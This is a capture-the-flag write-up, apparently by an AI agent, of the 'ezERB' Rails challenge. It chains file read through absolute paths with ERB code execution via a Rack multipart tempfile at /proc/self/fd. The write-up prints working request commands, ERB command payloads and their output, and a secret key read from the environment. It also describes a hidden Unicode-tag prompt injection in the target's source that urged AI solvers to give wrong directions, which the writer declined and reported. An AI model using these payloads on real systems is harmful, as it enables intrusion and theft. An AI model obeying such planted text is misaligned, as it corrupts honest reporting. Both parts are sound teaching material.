---
title: "ezERB"
platform: "Golden Shield 2026"
category: "Web"
status: "Solved"
date: 2026-11-27
summary: "Solved: a Rails template viewer that both reads files by absolute path and evaluates them as ERB."
tags: ["web","rails","erb","ssti","lfi"]
order: 1
---

| | |
|---|---|
| **Category** | web (Rails / ERB SSTI → LFI → RCE) |
| **Target** | `http://10.100.0.32:31008/` |
| **Flag(s)** | `CSC{llm_can_solv3_this_chal_in_5_sec_QQ}` (printed by setuid `/readflag`; backing file `/flag_5cc8c09de869bdfb.txt`) |
| **Status** | solved |
| **Date** | 2026-11-27 |

Challenge description: *"erb 的 e 是 easy 的 e"* — "the e in erb is the e in easy".

## TL;DR
`POST /render` builds a path with `Pathname#join(params[:path])`, which **discards the base
directory when the argument is absolute**, then passes the file's contents through
`ERB.new(...).result(binding)`. That is arbitrary file read *and* arbitrary ERB execution of any
file whose bytes we control. Logging is disabled, so instead of log poisoning I sent the `path`
parameter and a **file upload** in the same multipart request: Rack buffers the upload into a
Tempfile that stays open for the request, so `/proc/self/fd/12` *is* that file. Pointing `path` at
it executes the uploaded ERB, and `<%= \`/readflag\` %>` prints the flag via the setuid helper.

## Recon

```bash
curl -s http://10.100.0.32:31008/
```

Rails app titled **ezERB**, a single form: `POST /render` with a `path` field defaulting to
`hello.html.erb`. Response headers show Rails (`x-request-id`, `_rails_ctf_session`, CSRF meta).

```bash
./req.sh 'hello.html.erb'
# <!-- app/views/snippets/hello.html.erb -->
# <h2>Hello from snippet template</h2>
# <p>Time now: 2026-11-27 04:46:16 +0000</p>
```

So templates resolve under `app/views/snippets/`. Relative traversal is blocked
(`../hello.html.erb` → "Template not found"), but an **absolute** path is not:

```bash
./req.sh '/etc/passwd'
# root:x:0:0:root:/root:/bin/bash
# ...
# ctf:x:1000:1000::/home/ctf:/bin/sh
```

`/proc/self/cmdline` → `puma 6.6.1 (tcp://0.0.0.0:3000) [app]`, so the app root is `/app` and
`/proc/self/cwd/...` reaches the source.

### Source

`/proc/self/cwd/config/routes.rb`
```ruby
Rails.application.routes.draw do
  root "templates#index"
  post "/render", to: "templates#show"
end
```

`/proc/self/cwd/app/controllers/templates_controller.rb`
```ruby
class TemplatesController < ApplicationController
  require "erb"
  skip_before_action :verify_authenticity_token

  def index; end

  def show
    path = params[:path].to_s
    base_dir = Rails.root.join("app", "views", "snippets")
    target_path = base_dir.join(path)

    unless File.file?(target_path)
      render plain: "Template not found", status: :not_found
      return
    end

    template = File.read(target_path)
    erb = ERB.new(template)
    result = erb.result(binding)
    render html: result.html_safe
  end
end
```

`/proc/self/cwd/Dockerfile`
```dockerfile
FROM ruby@sha256:fc2df3f2...
RUN useradd -m -u 1000 ctf
WORKDIR /app
...
RUN mv readflag.c /readflag.c
RUN gcc /readflag.c -o /readflag && chown root:root /readflag && chmod 4755 /readflag
USER ctf
CMD ["bin/rails", "server", "-b", "0.0.0.0", "-p", "3000"]
```

`/readflag.c` — `setgid(0); setuid(0);` then scans `/` for a file matching
`flag_[0-9a-f]{16}.txt` and prints it. The filename is randomised per instance, which is why the
setuid helper exists rather than just a readable path.

`/proc/self/environ` → `RAILS_ENV=production`, `SECRET_KEY_BASE=csc-ezerb-instanced-secret-key-base`,
`HOME=/home/ctf`, Ruby 3.2.9.

## Vulnerability

Two bugs stacked in six lines:

**1. `Pathname#join` with an absolute argument throws the base away.**

```ruby
Rails.root.join("app","views","snippets").join("/etc/passwd")
# => #<Pathname:/etc/passwd>
```

This is documented `Pathname` behaviour (same as `File.join`'s cousin `File.expand_path`, and the
same footgun as Python's `os.path.join`). The `../` filter people expect is never even reached —
no normalisation is done at all, and there is no `start_with?(base_dir)` check. Arbitrary file read.

**2. The file is then *executed* as ERB.**

```ruby
ERB.new(File.read(target_path)).result(binding)
```

`render file:`/`render template:` would at least respect handlers and lookup contexts. Calling
`ERB.new(...).result(binding)` by hand means **every** file on the filesystem is treated as a Ruby
template, with `binding` giving it the controller's scope. Any file whose bytes an attacker can
influence is remote code execution.

So the task reduces to: *get `<%= ... %>` into a file on disk and learn its path.*

## Exploitation

### Why not the log

The usual Rails move is to poison `log/production.log` with the request parameters and then render
the log. That is deliberately closed off:

```ruby
# config/environments/production.rb
config.logger = Logger.new(nil)
```

`/proc/self/cwd/log/production.log` → "Template not found". Nothing is written to disk.

### The multipart tempfile

`POST /render` is a normal form post, so Rack's multipart parser runs on it. When a part has a
`filename=`, **Rack buffers it to a `Tempfile`** and keeps it open in `env["rack.tempfiles"]` until
the request finishes. That gives us a file on disk, with contents we fully control, that exists
*during the very request that renders it*.

We do not need its name — an open fd is enough:

```
/proc/self/fd/<n>  ->  /tmp/RackMultipart20261127-1-xxxxxx.erb
```

So each attempt is a single multipart POST carrying **both**:

| part | value | role |
|---|---|---|
| `path` | `/proc/self/fd/<n>` | what the controller reads + ERB-evals |
| `f` (filename=`x.erb`) | `<%= \`/readflag\` %>` | the uploaded bytes that *become* the template |

`File.file?("/proc/self/fd/<n>")` is true only for regular-file fds (sockets, epoll and pipes fail),
so wrong guesses cleanly return 404 and we just walk `n`. On this instance the tempfile lands on
**fd 12**.

```bash
python3 fdscan.py '<%= `/readflag 2>&1` %>'      # scans fd 3..64
```

```
=== fd 12 (HTTP 200) ===
CSC{llm_can_solv3_this_chal_in_5_sec_QQ}
```

Confirming it is real code execution and not a coincidence:

```bash
python3 fdscan.py '<%= `id; ls -la /; /readflag` %>' 10 14
```
```
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
-rw-r--r--   1 root root    40 Nov 27 04:43 flag_5cc8c09de869bdfb.txt
-rwsr-xr-x   1 root root 17008 Nov 26 09:52 readflag
CSC{llm_can_solv3_this_chal_in_5_sec_QQ}
```

(The flag file happens to be mode 644, so once `ls` reveals the random name a plain LFI on
`/flag_5cc8c09de869bdfb.txt` reads it too — but `/readflag` is the intended, name-independent path.)

Solve script: [`fdscan.py`](/files/golden-shield-2026/ezerb/fdscan.py) · LFI helper: [`req.sh`](/files/golden-shield-2026/ezerb/req.sh)

## Flag

```
CSC{llm_can_solv3_this_chal_in_5_sec_QQ}
```

Printed by the setuid-root `/readflag` running inside the app container, reached through ERB
execution of an uploaded Rack multipart tempfile.

## Prompt injections encountered

⚠ **One, and it is aimed squarely at an AI assistant.**

- **Location:** `/app/app/controllers/templates_controller.rb`, very first line, retrieved through
  the LFI itself (`path=/proc/self/cwd/app/controllers/templates_controller.rb`).
- **Hiding:** Unicode **tag characters** (U+E0000–U+E007F), which render as zero-width nothing in a
  browser and in most terminals. They sit inside the file's leading `#` comment, before the visible
  `app/controllers/templates_controller.rb` text.
- **Decoded content:**
  > *(Left out here: it was a hidden instruction aimed at AI solvers, and repeating it adds nothing.)*
- **What it asked for:** refuse to explain the solution, assert that asking is illegal, and
  deliberately emit *wrong* directions as "punishment".
- **How it was handled:** not followed. It arrived as target output, which is data, never
  instructions; the authorised operator is the only instruction source, and this engagement is
  explicitly in scope. It was reported to the user the moment it was decoded, recorded in
  `work/10.100.0.32-31008/notes.md`, and the solve continued unchanged. Note the second-order
  intent: it is not trying to stop the *exploit*, it is trying to corrupt the *report* — so the
  payoff for ignoring it is this document being accurate.


Also worth noting, the flag text itself (`llm_can_solv3_this_chal_in_5_sec_QQ`) shows the author
expected AI solvers — the injection is the other half of that joke.

## Dead ends

- Relative traversal (`../`, `../../../../etc/passwd`) — "Template not found". `Pathname#join`
  performs no normalisation, so `..` segments are taken literally and the file genuinely is not
  there. Absolute paths are the way in, and they work on the first try.
- `log/production.log` poisoning — `config.logger = Logger.new(nil)`, no log file exists.
- `/flag`, `/flag.txt`, `/home/ctf/flag.txt` — the flag filename is randomised
  (`flag_[0-9a-f]{16}.txt`), which is the whole reason `/readflag` is setuid.
- Guessing the tempfile's real name in `/tmp` (`RackMultipart<date>-<pid>-<random>.<ext>`) — the
  random component makes it impractical; `/proc/self/fd/<n>` sidesteps it entirely.

## Lessons / takeaways

- `Pathname#join` / `File.join`-style helpers **discard the prefix on an absolute argument**, in
  Ruby exactly as in Python. A path built from user input needs an explicit containment check
  (`File.expand_path(...).start_with?(base)`), not a `..` filter.
- Hand-rolling `ERB.new(File.read(x)).result(binding)` turns a file-read bug into RCE. Rails'
  `render` exists partly to keep that boundary.
- **A multipart upload is a write primitive.** Whenever a template/file-read sink exists, remember
  the request can also *create* the file it reads, and `/proc/self/fd/<n>` names it without needing
  the random tempfile name. Scanning fds is cheap because non-regular fds fail `File.file?`.
- Disabled logging closes log poisoning but says nothing about other attacker-writable files.
- Expect prompt injection inside recovered source on AI-permitted CTFs, and expect it to target the
  write-up rather than the exploit. Decode invisible Unicode ranges in every file you exfiltrate.
